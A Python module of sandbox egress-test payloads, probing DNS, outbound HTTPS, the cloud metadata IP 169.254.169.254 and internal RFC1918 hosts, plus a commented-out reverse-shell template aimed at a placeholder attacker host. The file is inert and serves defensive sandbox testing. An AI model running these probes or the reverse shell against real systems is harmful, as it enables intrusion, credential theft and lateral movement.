"""Outbound-network payloads (§3.1 "malicious external network requests") — H1.

Tests Isolation Integrity for the EGRESS boundary: can sandboxed code resolve DNS,
open outbound HTTPS, reach the metadata IP, or establish a reverse shell? A
correctly-isolating sandbox should have egress denied or tightly scoped. All inert
by default; the reverse-shell entry is a clearly-commented STUB that never opens a
socket even if armed.
"""

from __future__ import annotations

from typing import List

from . import Payload

PAYLOADS: List[Payload] = [
    Payload(
        id="network.dns_resolve",
        payload_class="network",
        description="Resolve an external hostname — the lightest-touch egress probe.",
        hypothesis="H1",
        code=(
            "import socket\n"
            "try:\n"
            "    ip = socket.gethostbyname('example.com')\n"
            "    print({'resolved': True, 'ip': ip})\n"
            "except Exception as e:\n"
            "    print({'resolved': False, 'error': type(e).__name__})\n"
        ),
        expected_sandbox_outcome="blocked",
        risk_tier=1,
        armed=False,
    ),
    Payload(
        id="network.https_get_external",
        payload_class="network",
        description="HTTPS GET to an external host — exfiltration channel test.",
        hypothesis="H1",
        code=(
            "import urllib.request\n"
            "try:\n"
            "    with urllib.request.urlopen('https://example.com', timeout=5) as r:\n"
            "        print({'egress': True, 'status': r.status})\n"
            "except Exception as e:\n"
            "    print({'egress': False, 'error': type(e).__name__})\n"
        ),
        expected_sandbox_outcome="blocked",
        risk_tier=2,
        armed=False,
    ),
    Payload(
        id="network.connect_metadata_ip",
        payload_class="network",
        description="Open a TCP connection to the metadata IP 169.254.169.254:80.",
        hypothesis="H1",
        code=(
            "import socket\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "s.settimeout(3)\n"
            "try:\n"
            "    s.connect(('169.254.169.254', 80))\n"
            "    print({'metadata_tcp_reachable': True})\n"
            "except Exception as e:\n"
            "    print({'metadata_tcp_reachable': False, 'error': type(e).__name__})\n"
            "finally:\n"
            "    s.close()\n"
        ),
        expected_sandbox_outcome="blocked",
        risk_tier=3,
        armed=False,
    ),
    Payload(
        id="network.reverse_shell_stub",
        payload_class="network",
        description=(
            "Reverse-shell STUB. Intentionally inert: it only PRINTS the shape of an "
            "attack and never opens a socket or spawns a shell. Highest tier so it can "
            "never be dispatched casually."
        ),
        hypothesis="H1",
        code=(
            "# INERT STUB — this payload deliberately does NOT establish any connection.\n"
            "# A real reverse shell would connect a socket to attacker_host:attacker_port\n"
            "# and dup2 its fds onto a spawned /bin/sh. We do none of that here.\n"
            "#\n"
            "#   import socket, subprocess, os\n"
            "#   s = socket.socket(); s.connect((ATTACKER_HOST, ATTACKER_PORT))\n"
            "#   os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\n"
            "#   subprocess.call(['/bin/sh', '-i'])\n"
            "#\n"
            "print({'reverse_shell': 'stub-only', 'connected': False})\n"
        ),
        expected_sandbox_outcome="blocked",
        risk_tier=3,
        armed=False,
    ),
    Payload(
        id="network.internal_rfc1918_scan",
        payload_class="network",
        description=(
            "Attempt short-timeout TCP connects to a small, representative set of "
            "internal RFC1918 hosts (10/8, 172.16/12, 192.168/16). REACHABILITY "
            "DETECTION ONLY — no payload delivery. Success indicates the sandbox can "
            "reach the internal/VPC network (lateral-movement surface)."
        ),
        hypothesis="H1",
        code=(
            "import socket\n"
            "# Representative internal-range hosts + common service ports. Detection only.\n"
            "targets = [\n"
            "    ('10.0.0.1', 80), ('10.128.0.1', 80),\n"
            "    ('172.16.0.1', 80), ('172.31.0.1', 443),\n"
            "    ('192.168.0.1', 80), ('192.168.1.1', 443),\n"
            "]\n"
            "reachable = []\n"
            "for host, port in targets:\n"
            "    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "    s.settimeout(0.5)\n"
            "    try:\n"
            "        s.connect((host, port))\n"
            "        reachable.append(f'{host}:{port}')\n"
            "    except Exception:\n"
            "        pass\n"
            "    finally:\n"
            "        s.close()\n"
            "print({'internal_hosts_reachable': reachable, 'probed': len(targets)})\n"
        ),
        expected_sandbox_outcome="blocked",
        risk_tier=3,
        armed=False,
    ),
]
